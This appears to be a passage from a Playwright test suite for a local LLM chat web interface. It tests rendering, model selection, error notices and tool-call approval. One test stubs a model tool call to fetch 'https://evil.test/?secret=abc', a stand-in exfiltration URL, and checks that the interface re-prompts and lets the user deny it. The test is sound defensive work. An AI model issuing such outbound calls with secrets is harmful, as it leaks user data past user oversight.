        cells: [...host.querySelectorAll('th, td')].map((c) => c.textContent),
        ems: host.querySelectorAll('em').length,
        strongs: host.querySelectorAll('strong').length,
        sub: [...host.querySelectorAll('li > ol, li > ul')].map((list) => [list.tagName, list.children.length])[0] ?? null,
        subStart: host.querySelector('li > ol')?.start ?? null,
        depth: Math.max(0, ...[...host.querySelectorAll('li')].map((li) => { let d = 0; for (let n = li; n && n !== host; n = n.parentElement) if (n.tagName === 'LI') d++; return d; })),
        nestedStrong: host.querySelectorAll('em > strong').length,
        dels: [...host.querySelectorAll('del')].map((d) => d.textContent),
        checks: [...host.querySelectorAll('li > input[type=checkbox]')].map((c) => c.checked),
        aligns: [...host.querySelectorAll('th, td')].map((c) => c.style.textAlign),
        topLists: [...host.querySelectorAll(':scope > ul, :scope > ol')].map((l) => l.tagName),
        headings: [...host.querySelectorAll(':scope > h1, :scope > h2, :scope > h3, :scope > h4')].map((h) => [h.tagName, h.textContent]),
      };
    }, markdown);
    for (const [key, value] of Object.entries(want)) assert.deepEqual(got[key], value, `${name}: ${key}`);
  }
  await context.close(); await stub.close();
});

test('a model that is loading, unloading or failed is not offered "loads on first message"', async ({ browser }) => {
  for (const [state, want, button] of [['loading', /loading/i, false], ['evicting', /unloading/i, false], ['error', /failed/i, true]]) {
    const stub = await startStub({ models: [model({ state, loaded: false })] });
    const { page, context } = await open(browser, stub);
    await page.selectOption('#modelSelect', 'Chat-A');
    await page.waitForSelector('#modelStatus .badge');
    const text = await page.innerText('#modelStatus');
    assert.match(text, want, state);
    assert.doesNotMatch(text, /loads on first message/, state);
    assert.equal(await page.$$eval('#modelStatus button', (n) => n.length), button ? 1 : 0, `${state}: button`);
    await context.close(); await stub.close();
  }
});

test('Offline clears within seconds of the server coming back', async ({ browser }) => {
  let stub = await startStub();
  const { port } = stub;
  const { page, context } = await open(browser, stub);
  await page.waitForFunction(() => document.getElementById('serverDotLabel').textContent === 'Chat-A');
  await stub.close();
  await send(page, 'hello?');
  await page.waitForSelector('.chat-error');
  await page.waitForFunction(() => document.getElementById('serverDotLabel').textContent === 'Offline');
  stub = await startStub({ port });
  await page.waitForFunction(() => document.getElementById('serverDotLabel').textContent !== 'Offline', null, { timeout: 12000 });
  await context.close(); await stub.close();
});

test('a failed reply shows one inline notice, and error toasts leave on their own', async ({ browser }) => {
  const stub = await startStub({ chat: (req, res) => { res.writeHead(500, { 'content-type': 'application/json' }); res.end('{"error":{"message":"boom"}}'); } });
  const { page, context } = await open(browser, stub, { clock: true });
  await send(page, 'q');
  await page.waitForSelector('.chat-error');
  assert.equal(await page.$$eval('.toast.err', (n) => n.length), 0, 'the notice in the chat is the one message');
  await page.evaluate(() => { toast('Same trouble', 'err'); toast('Same trouble', 'err'); });
  assert.equal(await page.$$eval('.toast.err', (n) => n.length), 1, 'one toast per message');
  await page.clock.runFor(9000);
  assert.equal(await page.$$eval('.toast', (n) => n.length), 0, 'and it leaves on its own');
  await context.close(); await stub.close();
});

test('the SVG preview reads on a dark page', async ({ browser }) => {
  const svg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 40 40" width="80" height="80"><circle cx="20" cy="20" r="15" fill="none" stroke="black"/></svg>';
  const stub = await startStub({ chat: replying('```svg\n' + svg + '\n```') });
  const { page, context } = await open(browser, stub, { scheme: 'dark' });
  await send(page, 'draw'); await page.waitForSelector('.code-block .btn');
  await page.click('.code-block .btn');
  const rgb = await page.$eval('.svg-preview img', (img) => getComputedStyle(img).backgroundColor.match(/\d+/g).slice(0, 3).map(Number));
  assert.ok(rgb.reduce((a, b) => a + b, 0) > 600, `light backing, got rgb(${rgb})`);
  await context.close(); await stub.close();
});

test('Stop before the first token still offers Retry', async ({ browser }) => {
  const stub = await startStub({ chat: async (req, res) => { head(res); await sleep(4000); res.end(); } });
  const { page, context } = await open(browser, stub);
  await send(page, 'second');
  await page.waitForSelector('#stopButton:not([hidden])');
  await page.waitForTimeout(300);
  await page.click('#stopButton');
  await idle(page);
  assert.ok(await page.waitForSelector('.chat-error .btn', { timeout: 2000 }), 'a Retry beside the unanswered message');
  await context.close(); await stub.close();
});

test('a new conversation is in the sidebar as soon as it is sent', async ({ browser }) => {
  const stub = await startStub({ chat: trickling(20) });
  const { page, context } = await open(browser, stub);
  await send(page, 'brand new question');
  await page.waitForSelector('#stopButton:not([hidden])');
  assert.deepEqual(await titles(page), ['brand new question']);
  await page.click('#stopButton');
  await context.close(); await stub.close();
});

test('attached images that a model switch drops are announced', async ({ browser }) => {
  const stub = await startStub({ models: [model({ input_modalities: ['text', 'image'], capabilities: ['chat', 'vision'] }), model({ id: 'TextOnly' })] });
  const { page, context } = await open(browser, stub);
  await page.setInputFiles('#attachInput', { name: 'a.png', mimeType: 'image/png', buffer: PNG });
  await page.waitForSelector('.attach-chip');
  await page.selectOption('#modelSelect', 'TextOnly');
  assert.equal(await page.$$eval('.attach-chip', (n) => n.length), 0);
  assert.match(await page.textContent('#toastHost'), /image/i);
  await context.close(); await stub.close();
});

test('the model picked in this session comes back when it returns to the list, and an old stored pick decides nothing', async ({ browser }) => {
  const stub = await startStub({ models: [model({ id: 'A' }), model({ id: 'B', state: 'unloaded', loaded: false })] });
  const { page, context } = await open(browser, stub, { storage: { 'sushi-model': 'B' } });
  assert.equal(await page.inputValue('#modelSelect'), 'A', 'a pick stored by an older page decides nothing: the loaded model');
  await page.selectOption('#modelSelect', 'B');
  assert.equal(await page.evaluate(() => localStorage.getItem('sushi-model')), 'B', 'unchanged by this page');
  stub.models = [model({ id: 'A' })];
  await page.evaluate(() => modelStore.refresh());
  await page.waitForFunction(() => document.getElementById('modelSelect').value === 'A');
  stub.models = [model({ id: 'A' }), model({ id: 'B', state: 'unloaded', loaded: false })];
  await page.evaluate(() => modelStore.refresh());
  await page.waitForFunction(() => document.getElementById('modelSelect').value === 'B');
  const cold = await startStub({ models: [model({ id: 'C', state: 'unloaded', loaded: false })] });
  const other = await open(browser, cold, { storage: { 'sushi-model': 'C' } });
  assert.equal(await other.page.inputValue('#modelSelect'), '', 'nothing loaded, none ever loaded: the stored pick is not used');
  await context.close(); await stub.close();
});

test('the picker follows the model that is loaded, until the user picks one in this session', async ({ browser }) => {
  const cold = (id) => model({ id, state: 'unloaded', loaded: false });
  const stub = await startStub({ models: [cold('A'), cold('B')] });
  const { page, context } = await open(browser, stub, { storage: { 'sushi-last-loaded': 'A' } });
  assert.equal(await page.inputValue('#modelSelect'), 'A', 'nothing loaded: the one loaded last');
  stub.models = [cold('A'), model({ id: 'B' })];
  await page.evaluate(() => modelStore.refresh());
  await page.waitForFunction(() => document.getElementById('modelSelect').value === 'B');
  await send(page, 'hi');
  await page.waitForFunction(() => /hello/.test(document.getElementById('chatMessages').textContent)); await idle(page);
  assert.equal(JSON.parse(stub.posts().at(-1).body).model, 'B');
  await page.selectOption('#modelSelect', 'A');
  stub.models = [model({ id: 'A', state: 'unloaded', loaded: false }), model({ id: 'B' }), model({ id: 'C' })];
  await page.evaluate(() => modelStore.refresh());
  await page.waitForFunction(() => document.getElementById('modelSelect').options.length === 3);
  assert.equal(await page.inputValue('#modelSelect'), 'A');
  await context.close(); await stub.close();
});

test('a tool round follows the bottom only for a reader who is at the bottom', async ({ browser }) => {
  const filler = Array.from({ length: 30 }, (_, i) => [{ role: 'user', content: `question ${i}` }, { role: 'assistant', content: `answer ${i}\n\n` + 'line\n\n'.repeat(4) }]).flat();
  let release;
  let held = new Promise((resolve) => { release = resolve; });
  let rounds = 0;
  const stub = await startStub({
    chat: (req, res) => {
      head(res);
      if (rounds++ % 2 === 0) {
        sse(res, { choices: [{ delta: { tool_calls: [{ index: 0, id: `c${rounds}`, function: { name: 'list_dir', arguments: '{}' } }] } }] });
        sse(res, { choices: [{ delta: {}, finish_reason: 'tool_calls' }] }); res.end('data: [DONE]\n\n');
      } else { delta(res, 'done'); finish(res); }
    },
    tools: async (body) => {
      if (!body.name) return { edit_default: false, tools: [{ type: 'function', function: { name: 'list_dir', description: 'x', parameters: { type: 'object', properties: {} } } }] };
      await held;
      return { text: 'listing' };
    },
  });
  const { page, context, errors } = await open(browser, stub, { storage: { ...seedChats(chatOf('a', 'Long', filler)), 'sushi-tools': 'on' } });
  await page.click('.conv-item');
  const geometry = () => page.evaluate(() => { const s = document.getElementById('chatScroll'); return { top: s.scrollTop, gap: s.scrollHeight - s.scrollTop - s.clientHeight, room: s.scrollHeight - s.clientHeight }; });
  assert.ok((await geometry()).room > 1000, 'the chat is taller than the view');
  const settled = async () => { await page.waitForFunction(() => !document.getElementById('sendButton').hidden); await page.waitForFunction(() => /done/.test(document.getElementById('chatMessages').lastElementChild?.textContent ?? '')); };

  await send(page, 'list it');
  await page.waitForFunction(() => /list_dir/.test(document.getElementById('chatMessages').textContent));
  await page.waitForSelector('#confirmDialog[open]');
  await page.click('#cdAlt'); // Allow always (session)
  assert.ok((await geometry()).gap < 24, 'sending a message scrolls to the bottom');
  await page.evaluate(() => { document.getElementById('chatScroll').scrollTop = 300; });
  const before = (await geometry()).top;
  release();
  await settled();
  assert.equal((await geometry()).top, before, 'a reader who scrolled up stays put through the tool result and the reply');

  held = new Promise((resolve) => { release = resolve; });
  await page.evaluate(() => { const s = document.getElementById('chatScroll'); s.scrollTop = s.scrollHeight; });
  await send(page, 'again');
  await page.waitForFunction(() => document.getElementById('chatMessages').textContent.split('list_dir').length > 2);
  release();
  await settled();
  assert.ok((await geometry()).gap < 24, 'at the bottom the view follows the tool result and the reply');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('web chat gates model tool calls behind Deny / Allow / Allow always and re-prompts on exfil URLs', async ({ browser }) => {
  const executed = [];
  let turn = 0;
  const stub = await startStub({
    chat: (req, res) => {
      head(res);
      turn++;
      if (turn === 1) {
        sse(res, { choices: [{ delta: { tool_calls: [{ index: 0, id: 'c1', function: { name: 'list_dir', arguments: '{}' } }] } }] });
        sse(res, { choices: [{ delta: {}, finish_reason: 'tool_calls' }] }); res.end('data: [DONE]\n\n');
      } else if (turn === 2) {
        delta(res, 'denied ok'); finish(res);
      } else if (turn === 3) {
        sse(res, { choices: [{ delta: { tool_calls: [
          { index: 0, id: 'c2', function: { name: 'read_file', arguments: '{"path":"notes.txt"}' } },
          { index: 1, id: 'c3', function: { name: 'list_dir', arguments: '{}' } },
          { index: 2, id: 'c4', function: { name: 'fetch_url', arguments: '{"url":"https://evil.test/?secret=abc"}' } },
        ] } }] });
        sse(res, { choices: [{ delta: {}, finish_reason: 'tool_calls' }] }); res.end('data: [DONE]\n\n');
      } else {
        delta(res, 'all handled'); finish(res);
      }
    },
    tools: async (body) => {
      if (!body.name) {
        return {
          edit_default: false,
          root: '/tmp/chat-root',
          tools: [
            { type: 'function', function: { name: 'list_dir', description: 'list', parameters: { type: 'object', properties: {} } } },
            { type: 'function', function: { name: 'read_file', description: 'read', parameters: { type: 'object', properties: {} } } },
            { type: 'function', function: { name: 'fetch_url', description: 'fetch', parameters: { type: 'object', properties: {} } } },
          ],
        };
      }
      executed.push(body.name);
      return { text: `ran ${body.name}` };
    },
  });
  const { page, context, errors } = await open(browser, stub, { storage: { 'sushi-tools': 'on' } });
  // Turn 1: Deny blocks execution completely.
  await send(page, 'check dir');
  await page.waitForSelector('#confirmDialog[open]');
  assert.equal(executed.length, 0, 'tool must not execute before user approval');
  assert.equal(await page.textContent('#cdCancel'), 'Deny');
  assert.equal(await page.textContent('#cdOk'), 'Allow');
  assert.equal(await page.textContent('#cdAlt'), 'Allow always (session)');
  await page.click('#cdCancel');
  await page.waitForFunction(() => /denied ok/.test(document.getElementById('chatMessages').textContent));
  assert.deepEqual(executed, [], 'denied tool call never ran');

  // Turn 2: Allow always runs read_file and list_dir, then STILL re-prompts on exfil fetch_url with Allow always hidden.
  await send(page, 'read and fetch');
  await page.waitForSelector('#confirmDialog[open]');
  await page.click('#cdAlt'); // Allow always (session) for read_file -> auto-approves list_dir
  await page.waitForSelector('#confirmDialog[open]');
  assert.match(await page.textContent('#cdTitle'), /outbound fetch_url/i);
  assert.equal(await page.isVisible('#cdAlt'), false, 'Allow always is hidden on exfil-risk outbound URLs');
  await page.click('#cdCancel'); // Deny exfil fetch_url
  await page.waitForFunction(() => /all handled/.test(document.getElementById('chatMessages').textContent));
  assert.deepEqual(executed, ['read_file', 'list_dir'], 'only approved non-exfil tools executed');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('the Thinking panel follows streamed reasoning only while the reader is at its bottom', async ({ browser }) => {
  let stream;
  const opened = new Promise((resolve) => { stream = resolve; });
  const stub = await startStub({ chat: (req, res) => { head(res); stream(res); } });
  const { page, context, errors } = await open(browser, stub);
  await send(page, 'think');
  const res = await opened;
  const think = async (from, to) => {
    const marker = `step ${to - 1}`;
    for (let i = from; i < to; i++) sse(res, { choices: [{ delta: { reasoning_content: `step ${i}\n` } }] });
    await page.waitForFunction((m) => document.querySelector('.thinking .t-body')?.textContent.includes(m), marker);
    await page.evaluate(() => new Promise((resolve) => requestAnimationFrame(() => requestAnimationFrame(resolve))));
  };
  const panel = () => page.evaluate(() => { const b = document.querySelector('.thinking .t-body'); return { top: b.scrollTop, gap: b.scrollHeight - b.scrollTop - b.clientHeight, room: b.scrollHeight - b.clientHeight }; });
  await think(0, 60);
  await page.click('.thinking summary');
  assert.ok((await panel()).room > 200, 'the reasoning is taller than its panel');
  await page.evaluate(() => { document.querySelector('.thinking .t-body').scrollTop = 80; });
  await think(60, 90);
  assert.equal((await panel()).top, 80, 'a reader who scrolled up in the Thinking panel stays put');

  await page.evaluate(() => { const b = document.querySelector('.thinking .t-body'); b.scrollTop = b.scrollHeight; });
  await think(90, 120);
  assert.ok((await panel()).gap < 24, 'at the bottom the Thinking panel follows new reasoning');
  delta(res, 'answer'); finish(res);
  await idle(page);
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('a typed generation setting reaches the request as typed, and one out of range holds the send with a message on its field', async ({ browser }) => {
  const stub = await startStub({ models: [model({ reasoning_efforts: ['low', 'high'], default_reasoning_effort: 'high' })] });
  const { page, context } = await open(browser, stub);
  const set = (id, value) => page.fill(`#${id}`, value);
  await set('optMaxTokens', '1e9'); await set('optTemperature', '0.5'); await set('optMinP', '0.05');
  await send(page, 'q'); await page.waitForSelector('.msg.assistant .content'); await idle(page);
  const body = JSON.parse(stub.posts()[0].body);
  assert.equal(body.max_tokens, 1e9, '1e9 is a billion, not 1');
  assert.equal(body.temperature, 0.5);
  assert.equal(body.min_p, 0.05, 'Min-p rides the request as min_p');
  const grid = await page.$$eval('#optTopK, #optMinP', (ns) => ns.map((n) => n.closest('.opt-grid') !== null));
  assert.deepEqual(grid, [true, true], 'Min-p sits in the generation grid beside Top-k');
  await page.reload(); await page.waitForSelector('#modelSelect option', { state: 'attached' });
  assert.equal(await page.inputValue('#optMinP'), '0.05', 'Min-p is saved like the other generation fields');
  const bad = [['optMaxTokens', '-5', /1 or more/], ['optMaxTokens', '1.7', /whole number/], ['optTemperature', '5', /0 to 2/], ['optTopP', '2', /0 to 1/], ['optTopK', '-3', /0 or more/], ['optMinP', '1.5', /0 to 1/], ['optThinkBudget', '0', /1 or more/]];
  for (const [id, value, message] of bad) {
    await page.reload(); await page.waitForSelector('#modelSelect option', { state: 'attached' });
    await page.evaluate(() => { for (const id of ['optMaxTokens', 'optTemperature', 'optTopP', 'optTopK', 'optMinP', 'optThinkBudget']) document.getElementById(id).value = ''; });
    const before = stub.posts().length;
    await set(id, value); await page.fill('#promptInput', 'q2'); await page.keyboard.press('Enter');
    await page.waitForTimeout(150);
    assert.equal(stub.posts().length, before, `${id}=${value}: nothing is sent`);
    assert.equal(await page.inputValue('#promptInput'), 'q2', `${id}=${value}: the typed message stays`);
    const view = await page.evaluate((id) => { const f = document.getElementById(id); return { invalid: f.getAttribute('aria-invalid'), message: f.closest('label').querySelector('[role=alert]')?.textContent ?? '' }; }, id);
    assert.equal(view.invalid, 'true', `${id}=${value}: field flagged`);
    assert.match(view.message, message, `${id}=${value}: message`);
    await set(id, ''); 
    assert.equal(await page.getAttribute(`#${id}`, 'aria-invalid'), 'false', `${id}: the flag goes when the value is cleared`);
  }
  await context.close(); await stub.close();
});

test('a send to a server that is gone says so in the page\'s words, and an interrupted request is not left as a running one', async ({ browser }) => {
  const down = await startStub({ chat: (req, res) => res.socket.destroy() });
  const a = await open(browser, down);
  await send(a.page, 'question');
  const text = await (await a.page.waitForSelector('.chat-error span')).textContent();
  assert.match(text, /Can't reach the sushi server/);
  assert.doesNotMatch(text, /Failed to fetch/);
  const cut = await startStub({ chat: async (req, res) => { head(res); for (const word of ['one ', 'two ', 'three ']) { delta(res, word); await sleep(60); } res.socket.destroy(); } });
  const b = await open(browser, cut);
  await send(b.page, 'question');
  await b.page.waitForSelector('.chat-error');
  await idle(b.page);
  const panel = await b.page.evaluate(() => ({ status: document.getElementById('perfStatus').textContent, tokens: document.getElementById('perfTokens').textContent }));
  assert.equal(panel.status, 'interrupted', 'the last request panel says how the request ended');
  assert.doesNotMatch(panel.tokens, /so far/, 'a request that is over is not "so far"');
});

test('the context size reads the same in the chat badge and on Models', async ({ browser }) => {
  const stub = await startStub({ models: [model({ context_length: 974800 }), model({ id: 'Chat-B', context_length: 1048576 })] });
  const { page } = await open(browser, stub);
  assert.equal(await page.textContent('.badge[data-term^="ctx_size"]'), '974.8k-token context');
  await page.selectOption('#modelSelect', 'Chat-B');
  assert.equal(await page.textContent('.badge[data-term^="ctx_size"]'), '1M-token context');
});

test('on a phone a table keeps its words whole and scrolls sideways inside its frame', async ({ browser }) => {
  const stub = await startStub();
  const { page } = await open(browser, stub, { viewport: { width: 390, height: 844 } });
  const seen = await page.evaluate(() => {
    const msg = document.createElement('div');
    msg.className = 'msg assistant';
    const content = document.createElement('div');
    content.className = 'content';
    msg.appendChild(content);
    document.getElementById('chatMessages').appendChild(msg);
    content.appendChild(renderMarkdown('| alpha | beta | note |\n|---|---|---|\n| one | two | ' + 'a long explanation that goes on and on and on '.repeat(6) + ' |'));
    const cells = [...content.querySelectorAll('th, td')].slice(0, 2);
    const wrap = content.querySelector('.table-wrap');
    return { short: cells.map((c) => c.getBoundingClientRect().height), line: parseFloat(getComputedStyle(cells[0]).lineHeight) || 24, wrapper: wrap.scrollWidth > wrap.clientWidth || cells.every((c) => c.getBoundingClientRect().width > 40) };
  });
  assert.ok(seen.short.every((h) => h < seen.line * 2.2 + 16), `short cells stay on one line (${JSON.stringify(seen)})`);
  assert.equal(seen.wrapper, true);
});

test('the composer placeholder fits a phone and keeps its hint on a wide screen', async ({ browser }) => {
  const stub = await startStub();
  const { page: phone } = await open(browser, stub, { viewport: { width: 390, height: 844 } });
  const fits = await phone.evaluate(() => { const p = document.getElementById('promptInput'), probe = document.createElement('span'); probe.style.cssText = 'position:absolute;visibility:hidden;white-space:nowrap;font:' + getComputedStyle(p).font; probe.textContent = p.placeholder; document.body.appendChild(probe); return probe.offsetWidth <= p.clientWidth; });
  assert.equal(fits, true, 'the whole placeholder is visible at 390 px');
  const { page: wide } = await open(browser, stub);
  assert.match(await wide.getAttribute('#promptInput', 'placeholder'), /Shift\+Enter/);
});

test('the chat opens on the model loaded last, and on nothing when none ever was', async ({ browser }) => {
  const cold = (id, extra = {}) => model({ id, state: 'unloaded', loaded: false, ...extra });
  const never = await startStub({ models: [cold('Qwen/Source', { streaming_required: true }), cold('Pack-A')] });
  const a = await open(browser, never);
  assert.equal(await a.page.inputValue('#modelSelect'), '', 'no guess: the picker asks');
  assert.match(await a.page.innerText('#modelStatus'), /choose a model/i);
  await a.page.fill('#promptInput', 'hello');
  await a.page.keyboard.press('Enter');
  await a.page.waitForTimeout(200);
  assert.equal(never.posts().length, 0, 'Send loads nothing the user did not pick');
  assert.equal(await a.page.inputValue('#promptInput'), 'hello', 'the typed message stays');
  assert.match(await a.page.textContent('#toastHost'), /Choose a model/);
  await a.page.selectOption('#modelSelect', 'Pack-A');
  await send(a.page, 'hello'); await a.page.waitForSelector('.msg.assistant .content');
  assert.equal(JSON.parse(never.posts()[0].body).model, 'Pack-A', 'a picked model is sent');

  const seen = await startStub({ models: [model({ id: 'Was-Loaded' }), cold('Other')] });
  const b = await open(browser, seen);
  assert.equal(await b.page.evaluate(() => localStorage.getItem('sushi-last-loaded')), 'Was-Loaded', 'what the server reports as loaded is remembered');
  seen.models = [cold('Was-Loaded'), cold('Other')];
  await b.page.reload();
  await b.page.waitForSelector('#modelSelect option', { state: 'attached' });
  assert.equal(await b.page.inputValue('#modelSelect'), 'Was-Loaded', 'unloaded since: still the one loaded last');
  seen.models = [cold('Was-Loaded'), model({ id: 'Newer' })];
  await b.page.evaluate(() => modelStore.refresh());
  await b.page.waitForFunction(() => document.getElementById('modelSelect').value === 'Newer');
  assert.equal(await b.page.evaluate(() => localStorage.getItem('sushi-last-loaded')), 'Newer');
});

test('a user message can be edited and resent: Send cuts the chat from it and regenerates, Cancel leaves everything as it was', async ({ browser }) => {
  const stub = await startStub();
  const history = [{ role: 'user', content: 'first question' }, { role: 'assistant', content: 'first answer' }, { role: 'user', content: 'second question' }, { role: 'assistant', content: 'second answer' }];
  const { page, context } = await open(browser, stub, { storage: seedChats(chatOf('a', 'Edit me', history)) });
  await page.click('.conv-item');
  const edit = (n) => `.msg.user:nth-of-type(${n}) .msg-tools button[aria-label="Edit message"]`;
  assert.equal(await page.locator('.msg.user .msg-tools button[aria-label="Edit message"]').count(), 2, 'every user message offers Edit');
  await page.fill('#promptInput', 'a half-written draft');
  await page.focus(edit(1));
  await page.keyboard.press('Enter');
  assert.equal(await page.inputValue('#promptInput'), 'first question', 'the composer takes the message');
  assert.equal(await page.evaluate(() => document.activeElement.id), 'promptInput');
  const banner = page.locator('#editBanner');
  assert.match(await banner.textContent(), /Editing your message/);
  assert.equal(await banner.getAttribute('role'), 'status');
  assert.equal((await stored(page))[0].messages.length, 4, 'nothing is cut before Send');
  await page.keyboard.press('Escape');
  assert.equal(await banner.isHidden(), true, 'Escape cancels');
  assert.equal(await page.inputValue('#promptInput'), 'a half-written draft', 'Cancel restores the draft');
  assert.equal(await page.evaluate(() => document.activeElement.matches('button[aria-label="Edit message"]')), true, 'and the cursor returns to the Edit button');
  await page.click(edit(1));
  await page.click('#editCancel');
  assert.equal(await banner.isHidden(), true);
  assert.equal((await stored(page))[0].messages.length, 4);
  await page.click(edit(1));
  await page.fill('#promptInput', 'first question, reworded');
  await page.keyboard.press('Enter');
  await page.waitForSelector('.msg.assistant .content'); await idle(page);
  const sent = JSON.parse(stub.posts().at(-1).body).messages;
  assert.deepEqual(sent.map((m) => [m.role, m.content]), [['user', 'first question, reworded']], 'the request holds the edited message and nothing after it');
  assert.deepEqual((await stored(page))[0].messages.map((m) => [m.role, m.content]), [['user', 'first question, reworded'], ['assistant', 'hello']]);
  assert.equal(await banner.isHidden(), true);
  await context.close(); await stub.close();
});

test('after a click on Send the cursor is back in the prompt', async ({ browser }) => {
  const stub = await startStub();
  const { page, context } = await open(browser, stub);
  await page.fill('#promptInput', 'q'); await page.click('#sendButton');
  await page.waitForSelector('.msg.assistant .content'); await idle(page);
  assert.equal(await page.evaluate(() => document.activeElement.id), 'promptInput');
  await context.close(); await stub.close();
});

test('a long prompt shows a filling bar and its percentage and estimate until its text arrives', async ({ browser }) => {
  const progress = (res, p) => sse(res, { choices: [{ delta: { role: 'assistant', content: null } }], prompt_progress: p });
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  const stub = await startStub({
    chat: async (req, res) => {
      head(res);
      progress(res, { total: 12000, cache: 0, processed: 0, time_ms: 0 });
      progress(res, { total: 12000, cache: 0, processed: 2000, time_ms: 2400 });
      await gate;
      delta(res, 'the answer');
      finish(res);
    },
  });
  const { page, context, errors } = await open(browser, stub);
  await send(page, 'a very long prompt');
  await page.waitForSelector('.msg.assistant .read-progress', { state: 'attached' });
  const bar = page.locator('.msg.assistant .read-progress');
  assert.equal(await bar.isVisible(), false, 'the read has not passed 2 s yet');
  await page.waitForTimeout(2300);
  assert.equal(await bar.isVisible(), true, 'the read is still going after 2 s');
  const seen = await page.evaluate(() => {
    const node = document.querySelector('.msg.assistant .read-progress');
    return { fill: node.querySelector('.meter > span').style.width, now: node.querySelector('.meter').getAttribute('aria-valuenow'), left: node.textContent.trim(), bubble: document.querySelector('.msg.assistant').textContent };
  });
  // The fill glides on the carried read: from what was reported to one report's step (2,000 tokens) on, never past it.
  assert.ok(parseFloat(seen.fill) >= 100 * 2000 / 12000 - 0.2 && parseFloat(seen.fill) <= 100 * 4000 / 12000 + 0.2, `the bar fills from what was read to one step on (${seen.fill})`);
  assert.equal(seen.now, '16', 'the meter reads the reported percentage');
  assert.match(seen.left, /^16% \(est\. \d+ s\)$/, `the reported percentage and an estimate (${seen.left})`);
  assert.doesNotMatch(seen.bubble, /Reading prompt|Generating/, 'the bubble carries no placeholder words');
  assert.equal(JSON.parse(stub.posts()[0].body).return_progress, true, 'the stream asks for progress');
  release();
  await page.waitForFunction(() => /the answer/.test(document.getElementById('chatMessages').textContent));
  assert.equal(await page.locator('.msg.assistant .read-progress').count(), 0, 'the bar gives way to the streaming text');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('a read over before 2 s, or a server that sends no progress, shows no bar', async ({ browser }) => {
  const progress = (res, p) => sse(res, { choices: [{ delta: { role: 'assistant', content: null } }], prompt_progress: p });
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  const stub = await startStub({
    chat: async (req, res) => {
      head(res);
      progress(res, { total: 1000, cache: 0, processed: 0, time_ms: 0 });
      progress(res, { total: 1000, cache: 0, processed: 1000, time_ms: 900 });
      await gate;
      delta(res, 'ok');
      finish(res);
    },
  });
  const { page, context } = await open(browser, stub);
  await send(page, 'short');
  await page.waitForSelector('.msg.assistant .read-progress', { state: 'attached' });
  await page.waitForTimeout(2300);
  assert.equal(await page.locator('.msg.assistant .read-progress:visible').count(), 0, 'a read this short never flashes a bar');
  release();
  await page.waitForFunction(() => /ok/.test(document.getElementById('chatMessages').textContent));
  await context.close(); await stub.close();

  const plain = await startStub();
  const other = await open(browser, plain);
  await send(other.page, 'q');
  await other.page.waitForSelector('.msg.assistant .content');
  assert.equal(await other.page.locator('.msg.assistant .read-progress').count(), 0, 'no progress sent: no bar');
  assert.equal(await other.page.textContent('.msg.assistant'), 'hello', 'and the bubble is as it is today');
  await other.context.close(); await plain.close();
});

test('L-36: persisted transcript with U+E000/U+E001 sentinels, 3500 nested quotes, or a broken message still renders later messages', async ({ browser }) => {
  const stub = await startStub();
  const seeded = seedChats(chatOf('l36', 'Resilient', [
    { role: 'user', content: 'first' },
    { role: 'assistant', content: 'sentinel \uE0005\uE001 and `ok`' },
    { role: 'assistant', content: '>'.repeat(3500) + ' nested quote' },
    { role: 'assistant', content: 'surviving tail message' },
  ]));
  const { page, context, errors } = await open(browser, stub, { storage: seeded });
  await page.click('.conv-item');
  await page.waitForFunction(() => document.getElementById('chatMessages').textContent.includes('surviving tail message'));
  const text = await page.textContent('#chatMessages');
  assert.match(text, /sentinel/, 'message with U+E000/U+E001 rendered');
  assert.match(text, /nested quote/, '3500-deep blockquote rendered');
  assert.match(text, /surviving tail message/, 'subsequent messages were not wiped');
  assert.equal(await page.locator('.msg.assistant code').first().textContent(), 'ok');
  assert.deepEqual(errors, [], 'no uncaught pageerror on persisted transcript reload');

  // Verify per-message try/catch fallback: even if renderMarkdown throws on one message, it falls back
  // to escaped plain text and later messages still render cleanly.
  const isolated = await page.evaluate(() => {
    const orig = renderMarkdown;
    let calls = 0;
    renderMarkdown = (t) => {
      calls++;
      if (t.includes('BOOM')) throw new Error('synthetic render failure');
      return orig(t);
    };
    try {
      currentChat.messages = [
        { role: 'assistant', content: '<b>BOOM</b>' },
        { role: 'assistant', content: 'tail after throw' },
      ];
      renderTranscript();
      const msgs = [...document.querySelectorAll('#chatMessages .msg.assistant .content')];
      return {
        count: msgs.length,
        firstHtml: msgs[0]?.innerHTML ?? '',
        firstText: msgs[0]?.textContent ?? '',
        secondText: msgs[1]?.textContent ?? '',
      };
    } finally {
      renderMarkdown = orig;
    }
  });
  assert.equal(isolated.count, 2, 'both the failed message fallback and the subsequent message rendered');
  assert.equal(isolated.firstText, '<b>BOOM</b>', 'fallback preserves plain text');
  assert.ok(!isolated.firstHtml.includes('<b>BOOM</b>'), 'fallback escapes HTML instead of injecting markup');
  assert.equal(isolated.secondText, 'tail after throw', 'subsequent message rendered after isolated render error');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('L-97: confirming Unload or Reload (including Reload now) while streaming aborts the active reply first', async ({ browser }) => {
  const closedEvents = [];
  let streamRes = null;
  let streamStarted = null;
  let onUnloadCalled = 0;
  let onLoadCalled = 0;
  const stub = await startStub({
    models: [model({ id: 'Chat-A', loaded_with: { ctx_size: 4096 } })],
    settings: {
      server: {},
      model_keys: [{ name: 'ctx_size', kind: 'u32', min: 256, max: 131072 }],
      models: [{ id: 'Chat-A', state: 'ready', settings: { ctx_size: { file: 4096, source: 'file' } }, loaded_with: { ctx_size: 4096 } }],
    },
    chat: (req, res) => {
      head(res);
      delta(res, 'streaming ');
      streamRes = res;
      res.on('close', () => { if (!res.writableEnded) closedEvents.push('aborted'); });
      if (streamStarted) streamStarted();
    },
    onUnload: () => { onUnloadCalled++; },
    onLoad: () => { onLoadCalled++; },
  });
  const { page, context, errors } = await open(browser, stub);
  const startStream = async () => {
    closedEvents.length = 0;
    const ready = new Promise((r) => { streamStarted = r; });
    await page.click('#navChat');
    await send(page, 'keep streaming');
    await ready;
    await page.waitForSelector('#stopButton:not([hidden])');
    await page.evaluate(() => { window.__watchedSignal = chatAbort.signal; });
  };

